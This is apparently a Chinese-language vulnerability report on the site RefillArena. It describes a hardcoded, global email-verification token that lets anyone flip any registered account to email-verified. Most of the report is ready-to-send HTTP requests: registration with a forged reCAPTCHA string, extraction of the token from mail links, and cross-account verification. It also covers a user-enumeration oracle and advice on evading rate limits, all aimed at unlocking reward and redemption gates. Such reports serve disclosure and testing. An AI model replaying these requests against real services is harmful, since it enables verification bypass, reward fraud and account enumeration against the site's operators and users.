# RefillArena 邮箱验证 token 全局常量 → 任意账号 emailVerified 翻真

## 一句话
`/api/verify-email` 的校验 token 是写死的全局常量（实测实例为 6 位数字 `773057`），与收件邮箱、账号、时间全部无关。任何人只要知道某个注册邮箱（且该账号存在未过期验证记录——注册即自动发信，新号天然满足），零 Cookie 提交该常量即可把该账号的 `emailVerified` 由 false 改为 true，彻底绕过邮箱所有权验证，并解开以 emailVerified 为前置的奖励领取门。

## 前置条件
1. 一个可收信的一次性邮箱：实测 `mail.tm` 的 `fldubai.com` 域可用、未被拉黑。
2. 能在该邮箱通过 `POST /api/register` 自助注册：`recaptchaToken` 传任意 `03AGdBq2` 开头的 48 位串即可过（服务端只校验字段存在/格式，不做真实 siteverify）。
3. 网络必须直连：`curl --noproxy '*'`，python 用 `requests.Session()` + `trust_env=False`。该站经平台代理会 TLS 握手失败，走代理得到的是假阴性。
4. 请求节奏串行 ≥2s：`/api/verify-email` 第 6 次起 IP 级 429（`"Too many requests"`，19B 纯 JSON 字符串）；`/api/resend-verification` 第 5 次起 429（65B），且频控先于鉴权触发。

## 复现步骤（实测可用）

### 0) 注册账号（自动触发验证邮件 → 产生验证记录）
```http
POST /api/register HTTP/1.1
Host: refillarena.com
Content-Type: application/json

{"name":"RA Probe","email":"<own-temp-mailbox>","password":"<own-pass>","confirmpassword":"<own-pass>","recaptchaToken":"03AGdBq2aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}
```
判据：`200 {"message":"User created"}`。注册成功即自动发一封 "Verify your email address"，也就是该账号天然具备一条未过期验证记录，这是后续常量 token 能生效的前提。

### 1) 触发/重发验证邮件
```http
POST /api/resend-verification HTTP/1.1
Host: refillarena.com
Cookie: __Secure-next-auth.session-token=<own-session>
Content-Type: application/json

{}
```
判据：`200 {"message":"Verification email sent successfully. Please check your inbox and spam folder."}`（92B）。

注意：该端点只按会话身份发信，**完全忽略 body.email**。把 body.email 换成买家邮箱 / 不存在域名 / 数字 12345，四种变体响应 sha 恒为 `0310c859c303a180`（len=92）。匿名空体 401 `{"message":"Unauthorized"}`，App Bearer 也 401。⇒ 不存在"给受害者邮箱发验证链接"的通道，这一步只是给自己造验证记录。

### 2) 从邮件里取 token（关键判据：跨邮箱比对）
取信后 GET 邮件正文里的 Mailgun 追踪链接（`https://<tenant>.r.af.d.sendibt2.com/tr/cl/...`），**必须 `allow_redirects=False`**，读 302 的 `Location`：
```
Location: https://refillarena.com/en/verify-email?token=773057&email=<收件箱>
```
用**第二个互不相关的邮箱**重复 0)–2)：`ra8704939o9b73bf1@fldubai.com` 与 `ra87049be28kfpjvqm@fldubai.com`、4 封 resend 邮件、4 个时间点，token 全部为 `773057`。
判据：两个不同邮箱的 token 完全相同 → 全局常量，与 email/账号/时间无关。

### 3) 主判据：匿名把 emailVerified 翻真
```http
POST /api/verify-email HTTP/1.1
Host: refillarena.com
Content-Type: application/json

{"email":"<目标注册邮箱>","token":"773057"}
```
判据（三档必须区分）：
- `200 {"message":"Email verified"}`（28B）→ 成功，状态真实落库。
- 同一请求重放：`400 {"message":"Email already verified"}`（36B）→ 一次性生效，排除"永远返回成功"的假阳性。
- `400 {"message":"Invalid token"}`（27B）→ token 不对，或该邮箱没有未过期验证记录。

**跨账号决定性证据**：用账号 A 邮件里取到的 `773057`，对账号 B 的邮箱提交，同样 `200 {"message":"Email verified"}`。A/B 重登后 `GET /api/auth/session` 的 `emailVerified` 均 false → true。

### 4) 生效确认（最大的复现陷阱）
```http
GET /api/auth/session HTTP/1.1
Host: refillarena.com
Cookie: __Secure-next-auth.session-token=<own-session>
```
注意：**验证成功后旧会话 JWT 里仍然写着 `emailVerified:false`**，必须重新走 `GET /api/auth/csrf` → `POST /api/auth/callback/credentials` 换一个新 JWT，才会看到 `true`。只查旧会话会误判为假成功。

### 5) 附带能力：匿名用户枚举 oracle
同一端点通过错误分支可区分账号是否存在（无需任何凭据）：
```http
POST /api/verify-email {"email":"<存在邮箱>","token":"garbage"}      → 400 {"message":"Invalid token"}   (27B)
POST /api/verify-email {"email":"<不存在邮箱>","token":"garbage"}    → 400 {"message":"User not found"}  (28B)
```
校验顺序为「先按 email 找验证记录，再比对 token」。

## 边界与阴性结论（避免过度声明）
- 常量 token 只对「存在未过期验证记录」的账号有效：从未触发过 resend 的自建账号 acctD 提交 `773057` 仍 `400 Invalid token`。注册即自动发信使新注册账号天然满足；老账号只要曾触发过一次也满足（以记录是否过期为准）。
- 仅翻转 `emailVerified`，不改密码、不改归属、不取得任何兑换凭证/订单数据。
- `token` 传 Mongo 操作符（如 `{"$ne":null}`）→ 400 Invalid token，对象未进入查询条件；字段名变体 `tokenId` / `verificationToken` / `code` 均无独立通道；重复参数 form 编码（`email=a&email=b`）→ 500 len=0，无利用价值。
- 频控是唯一的批量约束，且按 IP 计：verify 第 6 发起、resend 第 5 发起 429。

## 影响链
`emailVerified` 是站内多处业务门禁的前置。实测未验证账号提交奖励任务被 `403 "Please verify your email address before claiming rewards"`；翻真后该门禁解除。对礼品卡/积分兑换类站点，这等于零成本解锁"验证后才可用"的领奖/兑换入口（是否能最终取到卡仍取决于后续业务链，本条不宣称直接发卡）。

## 常见失败原因
1. **走了代理**：TLS 握手失败/响应被改写 → 全部 000 或异常，误判为不存在。
2. **没有重新登录**：旧会话 JWT 的 emailVerified 恒 false → 误判失败（最常见）。
3. **目标账号无验证记录**：从未触发过注册/重发信 → 恒 `Invalid token`。
4. **频控 429**：连续打超过 5 发，后续全部 429；换干净出口或串行 ≥2s。
5. **把 773057 当成所有站点的通用值**：该值是本实例的常量，换目标必须重新按第 2 步从邮件 URL 取真值再比对；判据始终是「两个互不相关邮箱是否拿到同一个 token」。
6. **recaptcha 字段**：不要省略 `recaptchaToken`，服务端校验字段存在；任意 `03AGdBq2` 开头 48 位串即可。